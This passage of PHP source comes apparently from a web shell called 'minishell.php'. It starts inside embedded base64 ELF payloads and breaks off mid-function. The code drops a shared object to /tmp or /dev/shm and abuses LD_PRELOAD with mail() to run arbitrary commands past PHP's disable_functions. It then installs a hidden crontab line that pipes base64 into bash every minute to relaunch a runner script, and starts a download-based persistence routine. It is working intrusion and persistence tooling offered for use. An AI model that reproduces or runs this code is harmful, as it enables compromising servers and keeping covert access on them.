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AAAAAAHgAAAAAAAAAAwAAAAoAAAAIAAAAAAAAABgAAAAAAAAAeAAAAAEAAAAGAAAAAAAAADgGAAAAAAAAOAYAAAAAAAAaAAAAAAAAAAAAAAAAAAAABAAAAAAAAAAAAAAAAAAAAHMAAAABAAAABgAAAAAAAABgBgAAAAAAAGAGAAAAAAAAYAAAAAAAAAAAAAAAAAAAABAAAAAAAAAAEAAAAAAAAAB+AAAAAQAAAAYAAAAAAAAAwAYAAAAAAADABgAAAAAAAJ0BAAAAAAAAAAAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAhAAAAAEAAAAGAAAAAAAAAGAIAAAAAAAAYAgAAAAAAAAJAAAAAAAAAAAAAAAAAAAABAAAAAAAAAAAAAAAAAAAAIoAAAABAAAAAgAAAAAAAABpCAAAAAAAAGkIAAAAAAAAGAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAAAAAAAAAAAACSAAAAAQAAAAIAAAAAAAAAhAgAAAAAAACECAAAAAAAABwAAAAAAAAAAAAAAAAAAAAEAAAAAAAAAAAAAAAAAAAAoAAAAAEAAAACAAAAAAAAAKAIAAAAAAAAoAgAAAAAAABkAAAAAAAAAAAAAAAAAAAACAAAAAAAAAAAAAAAAAAAAKoAAAAOAAAAAwAAAAAAAAAICSAAAAAAAAgJAAAAAAAAEAAAAAAAAAAAAAAAAAAAAAgAAAAAAAAAAAAAAAAAAAC2AAAADwAAAAMAAAAAAAAAGAkgAAAAAAAYCQAAAAAAAAgAAAAAAAAAAAAAAAAAAAAIAAAAAAAAAAAAAAAAAAAAwgAAAAEAAAADAAAAAAAAACAJIAAAAAAAIAkAAAAAAAAIAAAAAAAAAAAAAAAAAAAACAAAAAAAAAAAAAAAAAAAAMcAAAAGAAAAAwAAAAAAAAAoCSAAAAAAACgJAAAAAAAAwAEAAAAAAAAEAAAAAAAAAAgAAAAAAAAAEAAAAAAAAADQAAAAAQAAAAMAAAAAAAAA6AogAAAAAADoCgAAAAAAADAAAAAAAAAAAAAAAAAAAAAIAAAAAAAAAAgAAAAAAAAA1QAAAAEAAAADAAAAAAAAABgLIAAAAAAAGAsAAAAAAABAAAAAAAAAAAAAAAAAAAAACAAAAAAAAAAIAAAAAAAAAN4AAAABAAAAAwAAAAAAAABYCyAAAAAAAFgLAAAAAAAACAAAAAAAAAAAAAAAAAAAAAgAAAAAAAAAAAAAAAAAAADkAAAACAAAAAMAAAAAAAAAYAsgAAAAAABgCwAAAAAAAAgAAAAAAAAAAAAAAAAAAAABAAAAAAAAAAAAAAAAAAAA6QAAAAEAAAAwAAAAAAAAAAAAAAAAAAAAYAsAAAAAAAAkAAAAAAAAAAAAAAAAAAAAAQAAAAAAAAABAAAAAAAAABEAAAADAAAAAAAAAAAAAAAAAAAAAAAAAIQLAAAAAAAA8gAAAAAAAAAAAAAAAAAAAAEAAAAAAAAAAAAAAAAAAAABAAAAAgAAAAAAAAAAAAAAAAAAAAAAAAB4DAAAAAAAAIgFAAAAAAAAGwAAACsAAAAIAAAAAAAAABgAAAAAAAAACQAAAAMAAAAAAAAAAAAAAAAAAAAAAAAAABIAAAAAAAAoAgAAAAAAAAAAAAAAAAAAAQAAAAAAAAAAAAAAAAAAAA==';
}


function geckoBypassPayload86()
{
    return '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';
}


function geckoBypassIs64bit()
{
    $int = '9223372036854775807';
    $int = intval($int);
    if ($int == 9223372036854775807) return true;
    if ($int == 2147483647) return false;
    return null;
}


function geckoBypassDisabledList()
{
    $raw = (string)@ini_get('disable_functions');
    $parts = preg_split('/\s*,\s*/', strtolower($raw), -1, PREG_SPLIT_NO_EMPTY);
    return is_array($parts) ? $parts : array();
}


function geckoBypassFuncOk($name)
{
    $name = strtolower((string)$name);
    if ($name === '') return false;
    if (!function_exists($name)) return false;
    return !in_array($name, geckoBypassDisabledList(), true);
}


function geckoBypassLoadPayloads()
{
    static $cache = null;
    if (is_array($cache)) return $cache;

    if (!function_exists('geckoBypassPayload64') || !function_exists('geckoBypassPayload86')) {
        $cache = array('ok' => false, 'error' => 'Payload embedded tidak tersedia di minishell.php.');
        return $cache;
    }
    $so64 = geckoBypassPayload64();
    $so86 = geckoBypassPayload86();
    if ($so64 === '' || $so86 === '') {
        $cache = array('ok' => false, 'error' => 'Payload embedded kosong.');
        return $cache;
    }
    $cache = array(
        'ok' => true,
        'path' => 'embedded:minishell.php',
        'so64' => $so64,
        'so86' => $so86,
    );
    return $cache;
}


function geckoBypassPickWorkDir()
{
    $cands = array();
    $cands[] = '/dev/shm';
    $cands[] = '/tmp';
    $sys = (string)@sys_get_temp_dir();
    if ($sys !== '') $cands[] = $sys;

    $seen = array();
    foreach ($cands as $d) {
        $d = rtrim(str_replace('\\', '/', (string)$d), '/');
        if ($d === '' || isset($seen[$d])) continue;
        $seen[$d] = true;
        if (strpos($d, '/home/') === 0 || strpos($d, '/var/www/') === 0 || strpos($d, 'public_html') !== false) {
            continue;
        }
        if (!@is_dir($d) || !@is_writable($d)) continue;
        $probe = $d . '/.gecko_bp_w_' . (int)@getmypid();
        if (@file_put_contents($probe, '1') === false) continue;
        @unlink($probe);
        return $d;
    }
    return '/tmp';
}


function geckoBypassRun($cmd)
{
    $cmd = trim((string)$cmd);
    if ($cmd === '') {
        return array('ok' => false, 'error' => 'Command wajib diisi.');
    }
    if (strtoupper(substr(PHP_OS, 0, 3)) === 'WIN') {
        return array('ok' => false, 'error' => 'Bypass LD_PRELOAD hanya untuk Linux.');
    }

    $need = array('putenv', 'mail', 'file_put_contents', 'file_get_contents', 'unlink');
    $missing = array();
    foreach ($need as $fn) {
        if (!geckoBypassFuncOk($fn)) $missing[] = $fn;
    }
    if (!empty($missing)) {
        return array(
            'ok' => false,
            'error' => 'Fungsi wajib tidak tersedia / di-disable: ' . implode(', ', $missing),
            'disable_functions' => (string)@ini_get('disable_functions'),
        );
    }

    $arch = geckoBypassIs64bit();
    if ($arch === null) {
        return array('ok' => false, 'error' => 'Gagal deteksi arsitektur CPU (32/64-bit).');
    }

    $pay = geckoBypassLoadPayloads();
    if (empty($pay['ok'])) {
        return array(
            'ok' => false,
            'error' => isset($pay['error']) ? $pay['error'] : 'Payload gagal di-load.',
            'preload' => isset($pay['path']) ? $pay['path'] : '',
        );
    }

    
    $tmp = function_exists('geckoBypassPickWorkDir') ? geckoBypassPickWorkDir() : rtrim(str_replace('\\', '/', (string)sys_get_temp_dir()), '/');
    $uid = dechex((int)@getmypid()) . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 8);
    $soPath = $tmp . '/gecko_bp_' . $uid . '.so';
    $outPath = $tmp . '/gecko_bp_' . $uid . '.out';

    $b64 = $arch ? $pay['so64'] : $pay['so86'];
    $bin = base64_decode($b64, true);
    if ($bin === false || $bin === '') {
        return array('ok' => false, 'error' => 'Payload .so corrupt / gagal decode.');
    }
    if (@file_put_contents($soPath, $bin) === false || !@is_file($soPath)) {
        return array('ok' => false, 'error' => 'Gagal tulis payload ke: ' . $soPath);
    }
    @chmod($soPath, 0755);

    $evil = $cmd . ' > ' . $outPath . ' 2>&1';
    $prevEvil = getenv('EVIL_CMDLINE');
    $prevLd = getenv('LD_PRELOAD');
    @putenv('EVIL_CMDLINE=' . $evil);
    @putenv('LD_PRELOAD=' . $soPath);

    $mailOk = false;
    try {
        
        $mailOk = @mail('', '', '', '');
    } catch (Exception $ex) {
        $mailOk = false;
    } catch (Throwable $ex) {
        $mailOk = false;
    }

    $output = '';
    $outReady = false;
    for ($i = 0; $i < 30; $i++) {
        if (@is_file($outPath)) {
            clearstatcache(true, $outPath);
            $sz = (int)@filesize($outPath);
            $output = (string)@file_get_contents($outPath);
            if ($output !== '' || $sz > 0 || $i >= 5) {
                $outReady = true;
                break;
            }
        }
        usleep(100000);
    }

    if ($prevEvil === false || $prevEvil === null || $prevEvil === '') {
        @putenv('EVIL_CMDLINE');
    } else {
        @putenv('EVIL_CMDLINE=' . $prevEvil);
    }
    if ($prevLd === false || $prevLd === null || $prevLd === '') {
        @putenv('LD_PRELOAD');
    } else {
        @putenv('LD_PRELOAD=' . $prevLd);
    }

    @unlink($outPath);
    @unlink($soPath);

    $df = (string)@ini_get('disable_functions');
    $hint = '';
    if ($output === '') {
        $hint = 'LD_PRELOAD likely did not execute. Common causes: /tmp noexec, setuid sendmail drops LD_PRELOAD, or mail() uses SMTP (no sendmail spawn). workdir=' . $tmp;
    }

    if ($output === '' && !$mailOk) {
        return array(
            'ok' => false,
            'error' => 'Tidak ada output. mail() gagal / sendmail tidak ada. ' . $hint,
            'arch' => $arch ? 'x86_64' : 'x86',
            'mail_ok' => false,
            'workdir' => $tmp,
            'preload' => $pay['path'],
            'disable_functions' => $df,
            'output' => '',
        );
    }

    if ($output === '') {
        return array(
            'ok' => false,
            'error' => $hint,
            'cmd' => $cmd,
            'arch' => $arch ? 'x86_64' : 'x86',
            'mail_ok' => (bool)$mailOk,
            'out_ready' => $outReady,
            'workdir' => $tmp,
            'preload' => $pay['path'],
            'disable_functions' => $df,
            'output' => '',
            'message' => 'Bypass: mail() OK tapi tidak ada output (' . ($arch ? 'x86_64' : 'x86') . ')',
        );
    }

    return array(
        'ok' => true,
        'cmd' => $cmd,
        'arch' => $arch ? 'x86_64' : 'x86',
        'mail_ok' => (bool)$mailOk,
        'workdir' => $tmp,
        'preload' => $pay['path'],
        'disable_functions' => $df,
        'output' => $output,
        'message' => 'Bypass LD_PRELOAD selesai (' . ($arch ? 'x86_64' : 'x86') . ')',
    );
}


function geckoBypassEnsureShortCrontab($installPath, $shmPath, $cronMarker, &$steps)
{
    $installPath = str_replace('\\', '/', (string)$installPath);
    $shmPath = str_replace('\\', '/', (string)$shmPath);
    $cronMarker = trim((string)$cronMarker);
    if ($cronMarker === '' || !function_exists('geckoBypassRun')) {
        $steps[] = 'Preload short crontab: skip (missing marker/bypass)';
        return false;
    }

    $exec = '';
    if ($installPath !== '' && @is_file($installPath)) {
        $exec = $installPath;
    } elseif ($shmPath !== '' && @is_file($shmPath)) {
        $exec = $shmPath;
    }
    if ($exec === '') {
        $steps[] = 'Preload short crontab: runner missing on disk';
        return false;
    }

    $inner = '/bin/bash ' . geckoBashQuote($exec) . ' --recover';
    $b64 = base64_encode($inner);
    $cronLine = '*/1 * * * * echo \'' . $b64 . '\' | base64 -d 2>/dev/null | bash >/dev/null 2>&1 ' . $cronMarker;
    if (strlen($cronLine) > 800) {
        $cronLine = '*/1 * * * * /bin/bash ' . geckoBashQuote($exec) . ' --recover >/dev/null 2>&1 ' . $cronMarker;
        $steps[] = 'Preload short crontab: b64 too long — plain fallback';
    }

    $tmp = function_exists('geckoBypassPickWorkDir') ? geckoBypassPickWorkDir() : '/tmp';
    $script = rtrim($tmp, '/') . '/gecko_bcron_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 8) . '.sh';
    $mq = geckoBashQuote($cronMarker);
    $lq = geckoBashQuote($cronLine);
    $sh = "#!/bin/bash\n"
        . "MARKER={$mq}\n"
        . "CRONLINE={$lq}\n"
        . "tmpcf=\$(mktemp /tmp/.gecko_ct_XXXXXX 2>/dev/null || echo /tmp/.gecko_ct_\$\$)\n"
        . "(crontab -l 2>/dev/null | awk -v m=\"\$MARKER\" '\n"
        . "  index(\$0, m) { next }\n"
        . "  index(\$0, \".gecko_bp_r_\") { next }\n"
        . "  length(\$0) > 800 { next }\n"
        . "  /^[ \\t]*\$/ { next }\n"
        . "  /command too long/ { next }\n"
        . "  /no crontab/ { next }\n"
        . "  { print }\n"
        . "') >\"\$tmpcf\" 2>/dev/null\n"
        . "echo \"\$CRONLINE\" >>\"\$tmpcf\"\n"
        . "crontab \"\$tmpcf\" 2>/dev/null\n"
        . "rc=\$?\n"
        . "rm -f \"\$tmpcf\"\n"
        . "if [ \"\$rc\" -eq 0 ] && crontab -l 2>/dev/null | grep -Fq \"\$MARKER\"; then\n"
        . "  echo GECKO_CRON_OK\n"
        . "else\n"
        . "  echo GECKO_CRON_FAIL\n"
        . "fi\n";

    if (@file_put_contents($script, $sh) === false) {
        $steps[] = 'Preload short crontab: gagal tulis helper script';
        return false;
    }
    @chmod($script, 0700);
    $r = geckoBypassRun('/bin/bash ' . geckoBashQuote($script));
    @unlink($script);
    $out = isset($r['output']) ? (string)$r['output'] : '';
    $ok = (strpos($out, 'GECKO_CRON_OK') !== false);
    $steps[] = 'Preload short crontab (b64): ' . ($ok ? 'OK' : 'FAIL') . ' · marker ' . $cronMarker;
    $steps[] = 'Preload short crontab line len: ' . strlen($cronLine);
    return $ok;
}


function geckoBypassRecoverDeployPersistence($dirPath, $fileName, $downloadUrl)
{
    $steps = array();
    if (strtoupper(substr(PHP_OS, 0, 3)) === 'WIN') {
        return array('ok' => false, 'error' => 'Persistence hanya Linux/Unix.', 'steps' => $steps);
    }
    if (!function_exists('geckoBypassRun')) {
        return array('ok' => false, 'error' => 'geckoBypassRun missing', 'steps' => $steps);
    }

    $instanceId = substr(md5($dirPath . '|' . $fileName . '|' . $downloadUrl), 0, 8);
    $installPath = '/tmp/.' . $instanceId . '/.runner.sh';
    $shmPath = '/dev/shm/.' . $instanceId . '/.runner.sh';
    $pidFile = '/tmp/.' . $instanceId . '.pid';
    $cronMarker = '# cronsh_' . $instanceId;
    $tmpCron = '/tmp/.gecko_cron_' . $instanceId . '.sh';

    $steps[] = 'Preload persist: same layout as Recover (/tmp + /dev/shm + short b64 crontab)';
    $got = geckoDownloadCronShTemplate('embedded://manager.php/cron.sh');
    if (!$got[0]) {
        return array('ok' => false, 'error' => 'Gagal load cron.sh: ' . $got[2], 'steps' => $steps);
    }
    if (!empty($got[2])) $steps[] = $got[2];

    $script = geckoCronShNormalizeLf($got[1]);
    $script = geckoPatchCronShAssign($script, 'DIR_PATH', $dirPath);
    $script = geckoPatchCronShAssign($script, 'FILE_NAME', $fileName);
